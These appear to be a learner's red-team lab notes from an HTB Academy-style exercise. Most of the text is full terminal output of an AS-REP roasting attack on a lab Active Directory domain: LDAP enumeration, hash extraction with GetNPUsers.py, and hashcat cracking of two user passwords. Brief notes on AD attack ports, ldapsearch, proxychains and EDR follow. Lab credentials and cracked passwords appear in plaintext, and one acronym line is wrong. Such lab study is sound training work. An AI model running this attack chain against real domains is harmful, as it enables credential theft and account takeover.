```
❯ proxychains4 ldapsearch -x -H ldap://10.129.205.35 -s base -b "" "(objectClass=*)" defaultNamingContext
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/libproxychains4.so
[proxychains] DLL init: proxychains-ng 4.18
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.205.35:389  ...  OK
# extended LDIF
#
# LDAPv3
# base <> with scope baseObject
# filter: (objectClass=*)
# requesting: defaultNamingContext
#

#
dn:
defaultNamingContext: DC=INLANEFREIGHT,DC=LOCAL

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1

# 
❯ proxychains4 ldapsearch -x -H ldap://10.129.205.35 \
-D "htb-student@INLANEFREIGHT.LOCAL" -w 'HTB_@cademy_stdnt!' \
-b "DC=INLANEFREIGHT,DC=LOCAL" \
'(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' \
sAMAccountName
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/libproxychains4.so
[proxychains] DLL init: proxychains-ng 4.18
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.205.35:389  ...  OK
# extended LDIF
#
# LDAPv3
# base <DC=INLANEFREIGHT,DC=LOCAL> with scope subtree
# filter: (&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))
# requesting: sAMAccountName
#

# amber.smith, Users, INLANEFREIGHT.LOCAL
dn: CN=amber.smith,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
sAMAccountName: amber.smith

# jenna.smith, Users, INLANEFREIGHT.LOCAL
dn: CN=jenna.smith,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
sAMAccountName: jenna.smith

# carole.rose, Users, INLANEFREIGHT.LOCAL
dn: CN=carole.rose,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
sAMAccountName: carole.rose

# search reference
ref: ldap://ForestDnsZones.INLANEFREIGHT.LOCAL/DC=ForestDnsZones,DC=INLANEFREI
 GHT,DC=LOCAL

# search reference
ref: ldap://DomainDnsZones.INLANEFREIGHT.LOCAL/DC=DomainDnsZones,DC=INLANEFREI
 GHT,DC=LOCAL

# search reference
ref: ldap://INLANEFREIGHT.LOCAL/CN=Configuration,DC=INLANEFREIGHT,DC=LOCAL

# search result
search: 2
result: 0 Success

# numResponses: 7
# numEntries: 3
# numReferences: 3

# Part 2
❯ proxychains4 GetNPUsers.py INLANEFREIGHT.LOCAL/htb-student:'HTB_@cademy_stdnt!' \
-dc-ip 10.129.205.35 \
-request \
-format hashcat \
-outputfile asrep_hashes.txt
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/libproxychains4.so
[proxychains] DLL init: proxychains-ng 4.18
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.205.35:389  ...  OK
Name         MemberOf  PasswordLastSet             LastLogon                   UAC
-----------  --------  --------------------------  --------------------------  --------
amber.smith            2023-03-30 19:25:23.135840  2026-12-10 11:52:23.308355  0x410200
jenna.smith            2022-10-14 17:45:00.581111  2026-12-10 11:52:23.902011  0x410200
carole.rose            2022-10-14 17:45:03.377990  2026-12-10 11:52:24.480146  0x410200



[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.205.35:88  ...  OK
$krb5asrep$23$amber.smith@INLANEFREIGHT.LOCAL:4ddf311f686d16af41d932a40f4c6ae8$0d19d2b360dab9185a8d6169803febd037deb8d53419e76f96520e91b201b1bfa42551fdc7c9bb1e97ba0bd050cb5a27fc5b04dc65249a1f6cddc28c1e568f53b69d55c38ef94c9e54ca9f416e398809af391d32488c7182979a0e0e0854bdd4c65214a0b1e185927aeffde34f1f82d373e8d6d17bf95857969aa038dd1365f2c17f77ded81cdb7db1ff16b7572e4e6b35546a0b6f38acfc2f53bd29165c0ffdc181e0eea87b36018d34bfae7118b2c2f381dd7819c62a0ec39bb0cc51da2154da80f8a8611b6d4462f55c5a651d81181374703215aaa0b89d9f2e9598e9b707b010c9ceff7e8d3b0f8e64b5903d5252ff0c64e08741f6848e3f
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.205.35:88  ...  OK
$krb5asrep$23$jenna.smith@INLANEFREIGHT.LOCAL:23e5b50c8cc1436da9c745c3059228dd$1aea871d5000656299647f9394cc981ea74a641cc8ac6593ef9b865e87b5607a710666e20f7936c47a92733b9a9adbafa533585b73207fcec8ed3575f6a55186c3ab3302eedc2ad15c0638297feb02976c0d2c83985ef9261066e433a875ac30709891e26725b23eb7823dbec4e637f085483955e48f18b6d8ac42b8890f1f2ac4ded2f0875df535b5d0826eab142c212e7b48f3fe4ae581219ebfd3d9311dd6118d97760b852ba6c7889f31ab978f519f9070aa84914a3520ceaabff7f82726379b290fc4981426e7b2f7ddb12c1854c7094ae2c4bcf6d5da06adbef2134dda30688ff872ba9d10831884be7b87af0b311c2f5da07db49e3d15
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.205.35:88  ...  OK
$krb5asrep$23$carole.rose@INLANEFREIGHT.LOCAL:3822e2a64ebfc3ff36e4ea65f1c188be$a328ff68725e9dceac9f8b2e5801043e4f8b3d45539cb556b4b0408b1b44a1044f76340c3da4b3f60ccd3c03057d6126f21d5614a349ea559b83941408787a595c033ff66ac9187b2e57deca63ec12c8e9094ca1e6c4f1e5e82575e5721539b3002fba2af87e9a0c4f1ad32ded6fed80e2f20153ad55f2ded26a64cca13d93786232d2dc964730fa37a986e1c00a69e9c635a0242db4e5c4b7db19387aea40c535bc9e7f6b72e0b4a951c8bcdad17364b04139f833f28f41b1cc5321040b671bf2a880e4bbbe3bd5c5167c762ca8c205111676b0aa87e295e9ea8ace860baa8539f6613ee7916595e7338418e00462f976748cc8b8c8e72cda26

~/_/Red_Teaming                                                                           11:56:36 AM
❯ cat asrep_hashes.txt
$krb5asrep$23$amber.smith@INLANEFREIGHT.LOCAL:4ddf311f686d16af41d932a40f4c6ae8$0d19d2b360dab9185a8d6169803febd037deb8d53419e76f96520e91b201b1bfa42551fdc7c9bb1e97ba0bd050cb5a27fc5b04dc65249a1f6cddc28c1e568f53b69d55c38ef94c9e54ca9f416e398809af391d32488c7182979a0e0e0854bdd4c65214a0b1e185927aeffde34f1f82d373e8d6d17bf95857969aa038dd1365f2c17f77ded81cdb7db1ff16b7572e4e6b35546a0b6f38acfc2f53bd29165c0ffdc181e0eea87b36018d34bfae7118b2c2f381dd7819c62a0ec39bb0cc51da2154da80f8a8611b6d4462f55c5a651d81181374703215aaa0b89d9f2e9598e9b707b010c9ceff7e8d3b0f8e64b5903d5252ff0c64e08741f6848e3f
$krb5asrep$23$jenna.smith@INLANEFREIGHT.LOCAL:23e5b50c8cc1436da9c745c3059228dd$1aea871d5000656299647f9394cc981ea74a641cc8ac6593ef9b865e87b5607a710666e20f7936c47a92733b9a9adbafa533585b73207fcec8ed3575f6a55186c3ab3302eedc2ad15c0638297feb02976c0d2c83985ef9261066e433a875ac30709891e26725b23eb7823dbec4e637f085483955e48f18b6d8ac42b8890f1f2ac4ded2f0875df535b5d0826eab142c212e7b48f3fe4ae581219ebfd3d9311dd6118d97760b852ba6c7889f31ab978f519f9070aa84914a3520ceaabff7f82726379b290fc4981426e7b2f7ddb12c1854c7094ae2c4bcf6d5da06adbef2134dda30688ff872ba9d10831884be7b87af0b311c2f5da07db49e3d15
$krb5asrep$23$carole.rose@INLANEFREIGHT.LOCAL:3822e2a64ebfc3ff36e4ea65f1c188be$a328ff68725e9dceac9f8b2e5801043e4f8b3d45539cb556b4b0408b1b44a1044f76340c3da4b3f60ccd3c03057d6126f21d5614a349ea559b83941408787a595c033ff66ac9187b2e57deca63ec12c8e9094ca1e6c4f1e5e82575e5721539b3002fba2af87e9a0c4f1ad32ded6fed80e2f20153ad55f2ded26a64cca13d93786232d2dc964730fa37a986e1c00a69e9c635a0242db4e5c4b7db19387aea40c535bc9e7f6b72e0b4a951c8bcdad17364b04139f833f28f41b1cc5321040b671bf2a880e4bbbe3bd5c5167c762ca8c205111676b0aa87e295e9ea8ace860baa8539f6613ee7916595e7338418e00462f976748cc8b8c8e72cda26


❯ hashcat -m 18200 -a 0 asrep_hashes.txt /usr/share/wordlist/Passwords/Leaked-Databases/rockyou.txt
hashcat (v8.1.0) starting

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.5.78)
====================================
- Platform #01: NVIDIA CUDA [NVIDIA Corporation]
  * Device #01: NVIDIA GeForce RTX 3050 Laptop GPU, 3648/3790 MB (947 MB allocatable), 16MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Dictionary cache built:
* Filename..: /usr/share/wordlist/Passwords/Leaked-Databases/rockyou.txt
* Passwords.: 14344391
* Bytes.....: 139921497
* Speed.....: 1448 MiB/s
* Runtime...: 0.09s

Hashes: 3 digests; 3 unique digests, 3 unique salts
Bitmaps: 12 bits, 4096 entries, 0x00000fff mask, 16384 bytes
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Cracked hashes are saved to the potfile /home/ducky/.local/share/hashcat/hashcat.potfile

Host memory allocated for this attack: 782 MB (10009 MB free)

$krb5asrep$23$amber.smith@INLANEFREIGHT.LOCAL:4ddf311f686d16af41d932a40f4c6ae8$0d19d2b360dab9185a8d6169803febd037deb8d53419e76f96520e91b201b1bfa42551fdc7c9bb1e97ba0bd050cb5a27fc5b04dc65249a1f6cddc28c1e568f53b69d55c38ef94c9e54ca9f416e398809af391d32488c7182979a0e0e0854bdd4c65214a0b1e185927aeffde34f1f82d373e8d6d17bf95857969aa038dd1365f2c17f77ded81cdb7db1ff16b7572e4e6b35546a0b6f38acfc2f53bd29165c0ffdc181e0eea87b36018d34bfae7118b2c2f381dd7819c62a0ec39bb0cc51da2154da80f8a8611b6d4462f55c5a651d81181374703215aaa0b89d9f2e9598e9b707b010c9ceff7e8d3b0f8e64b5903d5252ff0c64e08741f6848e3f:teddybear
$krb5asrep$23$carole.rose@INLANEFREIGHT.LOCAL:3822e2a64ebfc3ff36e4ea65f1c188be$a328ff68725e9dceac9f8b2e5801043e4f8b3d45539cb556b4b0408b1b44a1044f76340c3da4b3f60ccd3c03057d6126f21d5614a349ea559b83941408787a595c033ff66ac9187b2e57deca63ec12c8e9094ca1e6c4f1e5e82575e5721539b3002fba2af87e9a0c4f1ad32ded6fed80e2f20153ad55f2ded26a64cca13d93786232d2dc964730fa37a986e1c00a69e9c635a0242db4e5c4b7db19387aea40c535bc9e7f6b72e0b4a951c8bcdad17364b04139f833f28f41b1cc5321040b671bf2a880e4bbbe3bd5c5167c762ca8c205111676b0aa87e295e9ea8ace860baa8539f6613ee7916595e7338418e00462f976748cc8b8c8e72cda26:jasmine
Approaching final keyspace - workload adjusted.


Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: asrep_hashes.txt
Time.Started.....: Thu Dec 10 11:58:19 2026 (1 sec)
Time.Estimated...: Thu Dec 10 11:58:20 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: Feed (/usr/share/wordlist/Passwords/Leaked-Databases/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 44795.1 kH/s (1.96ms) @ Accel:1024 Loops:1 Thr:32 Vec:1
Recovered........: 2/3 (66.67%) Digests, 2 (66.67%) new, 2/3 (66.67%) Salts
Remaining........: 1 (33.33%) Digests, 1 (33.33%) Salts
Recovered/Time...: CUR:2,2,2 EST:N/A,N/A,N/A (Min,Hour,Day)
Progress.........: 43033173/43033173 (100.00%)
Rejected.........: 21/43033173 (0.01%)
Restore.Point....: 14344391/14344391 (100.00%), Salt:1/3
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 0213Dom -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#01.: Temp: 39c Util: 71% Core:1500MHz Mem:6001MHz Bus:8x4

Started: Thu Dec 10 11:58:10 2026
Stopped: Thu Dec 10 11:58:20 2026

```

AES reproasting
* User required; Do not require kerberos pre auth 

TGT = ticket granting ticket 
TGT = ticket granting service

| Port / Protocol | Service                 | Primary Purpose                                   | Penetration Testing / Abuse Vectors                                                                   |
| :-------------- | :---------------------- | :------------------------------------------------ | :---------------------------------------------------------------------------------------------------- |
| **TCP 88**      | Kerberos                | Active Directory authentication                   | Ticket attacks such as **Pass-the-Ticket** and **Kerberoasting**                                      |
| **TCP 135**     | RPC Endpoint Mapper     | Remote Procedure Calls (RPC)                      | Service enumeration for lateral movement or remote code execution via **DCOM**                        |
| **TCP 139**     | NetBIOS Session Service | File sharing in legacy Windows systems            | Null sessions and general information gathering                                                       |
| **TCP 389**     | LDAP                    | Lightweight Directory Access Protocol (plaintext) | Enumerating Active Directory objects, users, and policies                                             |
| **TCP 445**     | SMB                     | File sharing and remote administration            | Exploits (e.g., **EternalBlue**), **SMB relay attacks**, and credential theft                         |
| **TCP 636**     | LDAPS                   | Secure LDAP (encrypted)                           | AD structure exposure (if misconfigured) and certificate-based attacks (e.g., **AD CS exploitation**) |

## Lightweight Directory Access Protocol (LDAP)


# Commands
``` Shell
ldapsearch -x -H <server-ip> -s base
# x = simple authenication, ananymous authentication
# H = Specify Ldap Server 
# s = limit query to only base objects and not subtree or children



```

## Proxy Chains
Chains multiple proxies together so, each node of the chain can't see the source IP address and for overall anonymity. Mostly used during pentest or users wanting privacy by routing traffic through "**TOR**".

### Configuration
Configuration file for Proxy Chains is located in ```/etc/Proxychains.conf```. Default Configuration file routes traffic through "**sock4 127.0.0.1 9050**"


## What is Endpoint Detection & Response
**EDR** is a solution/software that monitors endpoint activity, detects suspicious behaviors and helps security teams investigate and respond to threats in real time. Endpoint refers to company assets like laptop, PC, server and mobile devices. which serve as an entry point to attackers, protecting them is critical for reducing risk of cyber attacks. 

This solution/software relies on behavioral analysis and contextual signals, rather than traditional antivirus software which detect's with known signatures.

### How does EDR Work?
Tipical Lifecycle of EDR helps security teams monitor endpoints, identify threats and respond quickly. The process connects visible actions into four stages:

1. Continuous Monitoring:
	Monitor all the processes, file changes, network connection and user behavior. Helps determine normal activity and foundation for detecting abnormal activity.

2. Detection:
	Detect abnormal activity, file changes, uncommon network connections and user behavior. helps uncover known threats and advance threats.

3. Investigation: After detection, check logs, timestamps, activity.

4. Response: Block, Prune, stop the malicious process, user, file, activity.

